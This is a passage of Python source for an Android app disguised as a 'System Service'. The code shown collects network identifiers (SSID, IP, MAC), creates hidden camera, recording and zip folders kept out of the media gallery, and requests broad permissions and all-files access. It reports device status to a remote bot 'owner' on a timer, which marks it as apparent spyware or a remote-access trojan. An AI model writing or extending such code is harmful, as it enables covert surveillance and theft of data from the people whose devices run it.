            W = self.ac("android.net.wifi.WifiManager")
            wm = self.cast(W, self.ctx.getSystemService("wifi"))
            i = wm.getConnectionInfo()
            return "ssid %s\nip %s\nmac %s" % (i.getSSID(), local_ip(), i.getMacAddress())
        except Exception as exc:
            return "wifi err %s\nip %s" % (exc, local_ip())

    def vibrate(self, ms):
        if not self.ok:
            return
        try:
            v = self.cast(self.ac("android.os.Vibrator"), self.ctx.getSystemService("vibrator"))
            v.vibrate(ms)
        except Exception:
            pass

    def toast(self, text):
        if not self.ok:
            return
        try:
            T = self.ac("android.widget.Toast")
            self.ui(lambda: T.makeText(self.ctx, text, 1).show())
        except Exception:
            pass

    def cleanup(self):
        n = 0
        for sub in ("cam", "rec", "zip"):
            d = os.path.join(ROOT, sub)
            for name in os.listdir(d):
                try:
                    os.remove(os.path.join(d, name))
                    n += 1
                except Exception:
                    pass
        return n


def heartbeat():
    while True:
        time.sleep(HEARTBEAT_SEC)
        owner = CFG.get("owner")
        if owner and BOT and BOT.base:
            BOT.send(owner, "online %s - %s - %s" % (BUILD, AGENT.battery(), local_ip()))


def ticker():
    start = time.time()
    while True:
        time.sleep(5)
        glog("alive %ds" % int(time.time() - start))


# ---------------------------------------------------------------- boot
def prepare():
    global ROOT, CFG_PATH, NOACT
    base = os.getcwd()
    if not os.access(base, os.W_OK):
        import tempfile
        base = tempfile.gettempdir()
    ROOT = os.path.join(base, "svc")
    for sub in ("cam", "rec", "zip"):
        os.makedirs(os.path.join(ROOT, sub), exist_ok=True)
    open(os.path.join(ROOT, ".nomedia"), "a").close()
    CFG_PATH = os.path.join(ROOT, "cfg.json")
    NOACT = os.path.join(ROOT, ".noact")
    glog("root " + ROOT + " " + BUILD)


def boot():
    global AGENT, BOT, BOOTED
    if BOOTED:
        glog("boot skipped (already up)")
        return
    BOOTED = True

    try:
        prepare()
        load_cfg()
    except Exception:
        glog("prepare err " + traceback.format_exc(limit=2))
        return

    AGENT = Agent()
    BOT = Bot()
    try:
        BOT.load()
        BOT.start()
    except Exception:
        glog("bot err " + traceback.format_exc(limit=2))

    AGENT.setup()

    owner = CFG.get("owner")
    if not AGENT.ok:
        glog("bridge FAILED at " + AGENT.step)
        if owner and BOT.base:
            BOT.send(owner, "bridge FAILED at step '%s'\n\n<pre>%s</pre>"
                     % (AGENT.step, AGENT.err[-900:]))
        return

    threading.Thread(target=AGENT.arm, daemon=True).start()
    threading.Thread(target=ticker, daemon=True).start()
    time.sleep(0.5)
    threading.Thread(target=AGENT.probe_activity, daemon=True).start()
    threading.Thread(target=AGENT.request_all, daemon=True).start()
    threading.Thread(target=heartbeat, daemon=True).start()

    if owner and BOT.base:
        BOT.send(owner, "online %s - bridge up (sdk %d)" % (BUILD, AGENT.sdk))


def main(page: ft.Page):
    global PAGE, T_STATUS, T_DIAG
    PAGE = page
    page.title = "System Service"
    page.bgcolor = "#0a0a0a"
    page.padding = 12
    try:
        page.theme_mode = ft.ThemeMode.DARK
    except Exception:
        pass

    T_STATUS = ft.Text("starting", size=11, color="#9a9a9a")
    T_DIAG = ft.Text("", size=8, color="#555555", selectable=True)
    tok = ft.TextField(hint_text="bot token", value=BOT_TOKEN, text_size=11, dense=True)

    def save_tok(e):
        t = (tok.value or "").strip()
        if t and BOT:
            set_cfg("token", t)
            BOT.load()
            BOT.start()
            glog("token set")

    def do_perms(e):
        if AGENT and AGENT.ok:
            threading.Thread(target=AGENT.request_all, daemon=True).start()
        else:
            glog("no bridge: %s" % (AGENT.step if AGENT else "agent missing"))

    def do_files(e):
        glog(AGENT.open_all_files() if AGENT and AGENT.ok else "no bridge")

    def do_act(e):
        glog(AGENT.probe_activity(force=True) if AGENT else "no agent")

    def do_copy(e):
        try:
            page.set_clipboard("\n".join(LOG))
            glog("log copied")
        except Exception:
            glog("copy failed")

    page.add(ft.Column([
        ft.Text("System Service " + BUILD, size=13, weight=ft.FontWeight.BOLD, color="#d0d0d0"),
        T_STATUS,
        ft.Row([
            ft.ElevatedButton("permissions", on_click=do_perms, height=30),
            ft.ElevatedButton("all files", on_click=do_files, height=30),
            ft.ElevatedButton("probe act", on_click=do_act, height=30),
            ft.ElevatedButton("copy log", on_click=do_copy, height=30),
        ]),
        tok,
        ft.ElevatedButton("save token", on_click=save_tok, height=30),
        ft.Divider(height=8, color="#1a1a1a"),
        T_DIAG,
    ], spacing=6, scroll=ft.ScrollMode.AUTO))
    page.update()

    try:
        boot()
    except Exception:
        glog("boot crashed " + traceback.format_exc(limit=2))


if __name__ == "__main__":
    (getattr(ft, "run", None) or ft.app)(main)
